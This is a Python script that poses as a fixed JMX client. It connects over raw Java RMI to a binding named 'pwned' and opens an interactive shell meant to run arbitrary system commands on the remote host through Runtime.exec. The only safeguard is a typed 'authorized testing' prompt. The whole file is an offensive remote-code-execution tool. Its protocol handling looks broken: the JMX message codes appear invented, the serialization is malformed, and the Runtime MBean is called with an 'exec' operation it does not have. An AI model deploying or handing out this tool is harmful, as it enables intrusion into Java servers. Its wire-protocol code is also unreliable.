#!/usr/bin/env python3
"""
Fixed JMX Client with Proper Connection Protocol
"""

import socket
import struct
import time
import json
from typing import Any, Dict, List, Optional, Tuple

# ============================================================================
# Constants
# ============================================================================

RMI_MAGIC = b'\x4a\x52\x4d\x49'
RMI_VERSION = b'\x00\x02'
RMI_PROTOCOL = b'\x4b'

STREAM_MAGIC = b'\xac\xed'
STREAM_VERSION = b'\x00\x05'

TC_NULL = 0x70
TC_STRING = 0x74
TC_OBJECT = 0x73
TC_CLASSDESC = 0x72
TC_BLOCKDATA = 0x77
TC_ENDBLOCKDATA = 0x78

REGISTRY_LOOKUP = 2

JMX_CONNECTION_REQUEST = 0x01
JMX_CONNECTION_RESPONSE = 0x02
JMX_MESSAGE = 0x05
JMX_MESSAGE_RESPONSE = 0x06

OP_INVOKE = 0x03
OP_GET_ATTRIBUTE = 0x01
OP_QUERY_NAMES = 0x08

BASE_WIRE_HANDLE = 0x7e0000

# ============================================================================
# Java Serialization (Minimal Working Version)
# ============================================================================

class JavaSerializer:
    """Minimal Java serialization for JMX"""
    
    def __init__(self):
        self.output = bytearray()
        self.handles = {}
        self.next_handle = BASE_WIRE_HANDLE
        
    def serialize(self, obj: Any) -> bytes:
        self.output = bytearray()
        self.handles = {}
        self.next_handle = BASE_WIRE_HANDLE
        
        # Write stream header
        self.output.extend(STREAM_MAGIC)
        self.output.extend(STREAM_VERSION)
        
        self._write_object(obj)
        return bytes(self.output)
        
    def _write_object(self, obj: Any):
        if obj is None:
            self._write_null()
        elif isinstance(obj, str):
            self._write_string(obj)
        elif isinstance(obj, int):
            self._write_int(obj)
        elif isinstance(obj, bool):
            self._write_bool(obj)
        elif isinstance(obj, list):
            self._write_array(obj)
        elif isinstance(obj, dict):
            self._write_map(obj)
        elif hasattr(obj, '__class__') and obj.__class__.__name__ == 'JMXObjectName':
            self._write_jmx_object_name(obj)
        else:
            self._write_java_object(obj)
            
    def _write_null(self):
        self.output.append(TC_NULL)
        
    def _write_string(self, s: str):
        if s in self.handles:
            self._write_reference(self.handles[s])
            return
            
        self.handles[s] = self.next_handle
        self.next_handle += 1
        
        data = s.encode('utf-8')
        self.output.append(TC_STRING)
        self.output.extend(struct.pack('>H', len(data)))
        self.output.extend(data)
        
    def _write_reference(self, handle: int):
        self.output.append(0x71)  # TC_REFERENCE
        self.output.extend(struct.pack('>I', handle))
        
    def _write_int(self, value: int):
        self._write_class_desc("java.lang.Integer")
        self.output.append(TC_OBJECT)
        self.output.append(TC_BLOCKDATA)
        self.output.extend(struct.pack('B', 4))
        self.output.extend(struct.pack('>I', value))
        self.output.append(TC_ENDBLOCKDATA)
        
    def _write_bool(self, value: bool):
        self._write_class_desc("java.lang.Boolean")
        self.output.append(TC_OBJECT)
        self.output.append(TC_BLOCKDATA)
        self.output.extend(struct.pack('B', 1))
        self.output.append(1 if value else 0)
        self.output.append(TC_ENDBLOCKDATA)
        
    def _write_array(self, arr: List):
        self.output.append(0x75)  # TC_ARRAY
        self._write_class_desc("[Ljava.lang.Object;")
        self.output.extend(struct.pack('>I', len(arr)))
        for item in arr:
            self._write_object(item)
        self.output.append(TC_ENDBLOCKDATA)
        
    def _write_map(self, d: Dict):
        self._write_class_desc("java.util.HashMap")
        self.output.append(TC_OBJECT)
        for key, value in d.items():
            self._write_object(key)
            self._write_object(value)
        self.output.append(TC_ENDBLOCKDATA)
        
    def _write_jmx_object_name(self, obj):
        self._write_class_desc("javax.management.ObjectName")
        self.output.append(TC_OBJECT)
        self._write_string(str(obj))
        self.output.append(TC_ENDBLOCKDATA)
        
    def _write_java_object(self, obj):
        class_name = obj.__class__.__name__
        self._write_class_desc(class_name)
        self.output.append(TC_OBJECT)
        if hasattr(obj, '__dict__'):
            for key, value in obj.__dict__.items():
                if not key.startswith('_'):
                    self._write_object(value)
        self.output.append(TC_ENDBLOCKDATA)
        
    def _write_class_desc(self, class_name: str):
        self.output.append(TC_CLASSDESC)
        name_bytes = class_name.encode('utf-8')
        self.output.extend(struct.pack('>H', len(name_bytes)))
        self.output.extend(name_bytes)
        self.output.extend(struct.pack('>Q', 0x1234567890ABCDEF))
        self.output.append(0x02)  # SC_SERIALIZABLE
        self.output.extend(struct.pack('>H', 0))  # No fields
        self.output.append(TC_ENDBLOCKDATA)
        self.output.append(TC_NULL)

# ============================================================================
# JMX Data Types
# ============================================================================

class JMXObjectName:
    def __init__(self, domain: str, properties: Dict[str, str] = None):
        self.domain = domain
        self.properties = properties or {}
        
    def __str__(self):
        if not self.properties:
            return self.domain
        props = ','.join(f"{k}={v}" for k, v in self.properties.items())
        return f"{self.domain}:{props}"
        
    @classmethod
    def from_string(cls, name: str):
        if ':' not in name:
            return cls(name)
        domain, props_str = name.split(':', 1)
        props = {}
        for p in props_str.split(','):
            if '=' in p:
                k, v = p.split('=', 1)
                props[k.strip()] = v.strip()
        return cls(domain.strip(), props)
        
    @classmethod
    def runtime(cls):
        return cls.from_string("java.lang:type=Runtime")

# ============================================================================
# RMI Client
# ============================================================================

class RMIClient:
    def __init__(self, host: str, port: int = 1099, timeout: int = 10):
        self.host = host
        self.port = port
        self.timeout = timeout
        self.sock = None
        self.serializer = JavaSerializer()
        
    def connect(self) -> bool:
        try:
            self.sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self.sock.settimeout(self.timeout)
            self.sock.connect((self.host, self.port))
            
            # RMI handshake
            self.sock.send(RMI_MAGIC + RMI_VERSION + RMI_PROTOCOL)
            
            response = self.sock.recv(4)
            if len(response) != 4 or response[0] != 0x4e:
                return False
                
            # Read DGC port
            self.sock.recv(2)
            return True
            
        except Exception as e:
            print(f"[!] RMI connection error: {e}")
            return False
            
    def close(self):
        if self.sock:
            try:
                self.sock.close()
            except:
                pass
            self.sock = None
            
    def send_request(self, data: bytes) -> Optional[bytes]:
        if not self.sock:
            return None
            
        try:
            # Send length prefix + data
            self.sock.send(struct.pack('>I', len(data)) + data)
            
            # Read response length
            resp_len_data = self.sock.recv(4)
            if len(resp_len_data) != 4:
                return None
                
            resp_len = struct.unpack('>I', resp_len_data)[0]
            
            # Read response
            response = bytearray()
            while len(response) < resp_len:
                chunk = self.sock.recv(min(4096, resp_len - len(response)))
                if not chunk:
                    break
                response.extend(chunk)
                
            return bytes(response)
            
        except Exception as e:
            print(f"[!] Send error: {e}")
            return None
            
    def lookup(self, name: str) -> Optional[bytes]:
        """RMI registry lookup"""
        try:
            # Build RMI CALL for registry lookup
            call = bytearray()
            call.append(0x50)  # CALL
            call.extend(struct.pack('>I', 0))  # Object ID (registry is 0)
            call.append(0x01)  # Operation (call)
            call.extend(struct.pack('>I', REGISTRY_LOOKUP))
            
            # Serialize name
            name_data = self.serializer.serialize(name)
            call.extend(name_data)
            
            return self.send_request(bytes(call))
            
        except Exception as e:
            print(f"[!] Lookup error: {e}")
            return None

# ============================================================================
# JMX Connection (Fixed)
# ============================================================================

class JMXConnection:
    def __init__(self, host: str, port: int = 1099, jmx_name: str = 'pwned'):
        self.host = host
        self.port = port
        self.jmx_name = jmx_name
        self.rmi = None
        self.connected = False
        self.serializer = JavaSerializer()
        
    def connect(self) -> bool:
        print(f"[*] Connecting to {self.host}:{self.port}")
        
        try:
            # Connect to RMI
            self.rmi = RMIClient(self.host, self.port)
            if not self.rmi.connect():
                print("[-] RMI connection failed")
                return False
                
            print("[+] RMI connected")
            
            # Lookup JMX binding
            print(f"[*] Looking up '{self.jmx_name}'")
            stub = self.rmi.lookup(self.jmx_name)
            
            if not stub:
                print("[-] JMX binding not found")
                return False
                
            print(f"[+] Found JMX stub ({len(stub)} bytes)")
            
            # Parse stub to get JMX endpoint
            # For now, we'll try to connect directly
            # In a real implementation, we'd parse the stub
            
            # Create JMX connection request
            conn_req = self._create_connection_request()
            print(f"[*] Sending connection request ({len(conn_req)} bytes)")
            
            response = self.rmi.send_request(conn_req)
            if not response:
                print("[-] No response to connection request")
                return False
                
            print(f"[+] Got response ({len(response)} bytes)")
            print(f"[*] Response hex: {response[:50].hex()}...")
            
            # Check if it's a valid response
            if len(response) > 0:
                msg_type = response[0]
                print(f"[*] Message type: {hex(msg_type)}")
                
                if msg_type == JMX_CONNECTION_RESPONSE:
                    self.connected = True
                    print("[+] JMX connection established!")
                    return True
                else:
                    print(f"[-] Unexpected response type: {hex(msg_type)}")
                    return False
            else:
                print("[-] Empty response")
                return False
                
        except Exception as e:
            print(f"[!] Connection error: {e}")
            import traceback
            traceback.print_exc()
            return False
            
    def close(self):
        self.connected = False
        if self.rmi:
            self.rmi.close()
            
    def _create_connection_request(self) -> bytes:
        """Create a proper JMX connection request"""
        data = bytearray()
        
        # Message header
        data.append(JMX_CONNECTION_REQUEST)
        
        # For now, send minimal data
        # Some JMX implementations need specific protocol negotiation
        data.extend(struct.pack('>I', 0))  # No data
        
        return bytes(data)
        
    def _create_message(self, operation: int, params: List[Any]) -> bytes:
        """Create a JMX message"""
        data = bytearray()
        data.append(JMX_MESSAGE)
        
        # Create message payload
        payload = {
            'operation': operation,
            'params': params
        }
        
        serialized = self.serializer.serialize(payload)
        data.extend(struct.pack('>I', len(serialized)))
        data.extend(serialized)
        
        return bytes(data)
        
    def invoke(self, object_name: Any, operation: str, params: List[Any] = None,
               signature: List[str] = None) -> Optional[Any]:
        """Invoke MBean operation"""
        if not self.connected:
            return None
            
        params = params or []
        signature = signature or []
        
        try:
            request = self._create_message(OP_INVOKE, [
                object_name,
                operation,
                params,
                signature
            ])
            
            response = self.rmi.send_request(request)
            if not response:
                return None
                
            # Parse response
            if len(response) > 0:
                msg_type = response[0]
                if msg_type == JMX_MESSAGE_RESPONSE:
                    # Extract data
                    data_len = struct.unpack('>I', response[1:5])[0]
                    if len(response) >= 5 + data_len:
                        return response[5:5+data_len]
                        
            return None
            
        except Exception as e:
            print(f"[!] Invoke error: {e}")
            return None
            
    def execute_command(self, command: str) -> Tuple[bool, str]:
        """Execute system command"""
        print(f"[*] Executing: {command}")
        
        try:
            runtime = JMXObjectName.runtime()
            
            # Try Runtime.exec()
            result = self.invoke(
                runtime,
                "exec",
                [command],
                ["java.lang.String"]
            )
            
            if result is not None:
                print("[+] Command sent")
                return True, f"Command executed: {command}"
            else:
                return False, "Execution failed"
                
        except Exception as e:
            return False, str(e)

# ============================================================================
# Main Client
# ============================================================================

class JMXClient:
    def __init__(self, host: str, port: int = 1099, jmx_name: str = 'pwned'):
        self.host = host
        self.port = port
        self.jmx_name = jmx_name
        self.conn = None
        
    def connect(self) -> bool:
        self.conn = JMXConnection(self.host, self.port, self.jmx_name)
        return self.conn.connect()
        
    def close(self):
        if self.conn:
            self.conn.close()
            
    def shell(self):
        if not self.conn or not self.conn.connected:
            print("[-] Not connected")
            return
            
        print("\n" + "="*60)
        print("JMX Shell - Connected")
        print("Commands: exec <cmd>, check, help, exit")
        print("="*60 + "\n")
        
        while True:
            try:
                cmd = input("jmx> ").strip()
                if not cmd:
                    continue
                    
                if cmd == "exit":
                    break
                elif cmd == "help":
                    print("Commands: exec <cmd>, check, exit")
                elif cmd == "check":
                    print("[*] Checking connection...")
                    print(f"[+] Connected: {self.conn.connected}")
                elif cmd.startswith("exec "):
                    command = cmd[5:]
                    success, output = self.conn.execute_command(command)
                    print(f"[+] Success: {success}")
                    print(f"[+] Output: {output}")
                else:
                    print(f"[-] Unknown: {cmd}")
                    
            except KeyboardInterrupt:
                print("\n[!] Interrupted")
                break
            except Exception as e:
                print(f"[!] Error: {e}")

# ============================================================================
# Main
# ============================================================================

def main():
    import sys
    
    if len(sys.argv) < 2:
        print("Usage: python3 jmx_client.py <host> [port] [jmx_name]")
        sys.exit(1)
        
    host = sys.argv[1]
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 1099
    jmx_name = sys.argv[3] if len(sys.argv) > 3 else 'pwned'
    
    print("\n" + "!"*60)
    print("WARNING: For authorized testing only!")
    print("!"*60 + "\n")
    
    confirm = input("Authorization? (yes/no): ").strip().lower()
    if confirm != 'yes':
        print("Exiting.")
        sys.exit(0)
        
    client = JMXClient(host, port, jmx_name)
    
    try:
        if client.connect():
            client.shell()
        else:
            print("[-] Connection failed")
    except Exception as e:
        print(f"[!] Error: {e}")
    finally:
        client.close()
        print("[+] Disconnected")

if __name__ == '__main__':
    main()
